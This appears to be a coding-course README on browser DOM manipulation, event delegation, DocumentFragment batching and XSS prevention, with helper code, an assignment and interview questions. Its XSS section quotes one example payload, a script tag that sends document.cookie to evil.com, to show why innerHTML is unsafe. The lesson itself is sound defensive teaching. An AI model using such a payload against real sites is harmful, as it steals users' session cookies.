# Day 11: DOM and Events

Welcome to **Day 11** of the MERN60 Challenge! In this session, we dive deep into browser Document Object Model (DOM) manipulation, event bubbling, capturing, event delegation, and performance optimization techniques.

---

## 1. Learning Objectives

By the end of this day, you will be able to:
1. **Query and Manipulate DOM Safely**: Understand the security risks of `innerHTML` versus safe APIs like `textContent` and proper HTML entity escaping to prevent Cross-Site Scripting (XSS).
2. **Master Event Architecture**: Explain event phases (capturing, target, bubbling) and implement **event delegation** to handle dynamic elements efficiently with minimal event listeners.
3. **Optimize UI Performance**: Utilize `DocumentFragment` to batch DOM updates and implement debounced event handlers for high-frequency events like `input` or `scroll`.
4. **Build Interactive UI Controllers**: Construct modular, testable UI controllers that coordinate state changes, keyboard shortcuts, filtering, and search.

---

## 2. Topic Explanation

### A. Security: `textContent` vs `innerHTML` & XSS Prevention
When injecting dynamic user input into the DOM:
- **`innerHTML`**: Parses the string as HTML. If a user inputs `<script>fetch('https://evil.com/'+document.cookie)</script>`, the browser executes it. This is **XSS**.
- **`textContent`**: Treats the value strictly as text. Any HTML tags are displayed raw, neutralizing script execution.
- **HTML Escaping Helper**: When dynamic HTML templates are necessary, characters like `&`, `<`, `>`, `"`, and `'` must be explicitly escaped into safe HTML entities (`&amp;`, `&lt;`, etc.).

### B. Event Delegation Pattern
Instead of attaching individual click listeners to dozens or hundreds of list items (which consumes memory and breaks when new items are added dynamically):
1. Attach a **single listener** to a common parent container.
2. Listen for events as they **bubble up** from targets.
3. Use `event.target.closest(selector)` to verify if the clicked element (or its parent) matches your target selector.

### C. Performance Optimization with `DocumentFragment`
Modifying the live DOM inside loops causes heavy **reflows and repaints**. A `DocumentFragment` exists purely in memory. You append elements to the fragment first, then append the fragment to the live DOM in a **single reflow**.

---

## 3. Practical Examples

### Safe HTML Escaping
```javascript
export function escapeHTML(str) {
  return String(str ?? '')
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#039;');
}
```

### Event Delegation Utility
```javascript
export function delegateEvent(container, eventType, targetSelector, handler) {
  container.addEventListener(eventType, (event) => {
    const matchedTarget = event.target.closest(targetSelector);
    if (matchedTarget && container.contains(matchedTarget)) {
      handler.call(matchedTarget, event, matchedTarget);
    }
  });
}
```

---

## 4. Coding Assignment

Implement `domController.js` providing:
- `escapeHTML(str)`
- `debounce(func, wait)`
- `delegateEvent(container, eventType, targetSelector, handler)`
- `TodoListController` class supporting `addTodo`, `toggleTodo`, `deleteTodo`, `setFilter`, search, keyboard shortcuts (`Enter` to add), and efficient rendering via `DocumentFragment`.

---

## 5. Expected Output
- Todos can be added via text input and `Enter` key.
- Toggling and deleting actions work seamlessly via delegated event listeners on the container.
- Filtering ('all', 'active', 'completed') and debounced searching isolate matching todos instantly.
- All unit tests pass successfully.

---

## 6. Interview Questions

1. **What is the difference between event bubbling and event capturing?**
   * *Answer*: In capturing phase, the event starts from the root and propagates down to the target element. In bubbling phase, the event starts at the target and bubbles up to the root. Most event listeners execute during the bubbling phase.
2. **Why is `event.target` different from `event.currentTarget`?**
   * *Answer*: `event.target` is the actual element that triggered the event (e.g., the clicked button inside a list item). `event.currentTarget` is the element to which the event handler has been attached (e.g., the container element).
3. **How does event delegation improve application performance?**
   * *Answer*: It reduces the number of event listeners attached to the DOM, saving memory and avoiding the need to re-attach listeners when dynamic items are added or removed.
4. **What is a Reflow vs Repaint?**
   * *Answer*: Reflow happens when browser recalculates layout geometry (dimensions, position). Repaint happens when visual styling changes (colors, visibility) without altering layout. Reflows are much more computationally expensive.

---

## 7. Testing Instructions

Run the unit tests using Node's built-in test runner:
```bash
node --test curriculum/02-advanced-js-react/day-11-dom-and-events/solution.test.js
```

---

## 8. Completion Criteria
- [x] `domController.js` implemented with XSS escaping, debounce, delegation, and TodoListController.
- [x] `solution.test.js` passing all unit tests with mock DOM stubs.
- [x] `README.md` complete with comprehensive explanations and interview questions.
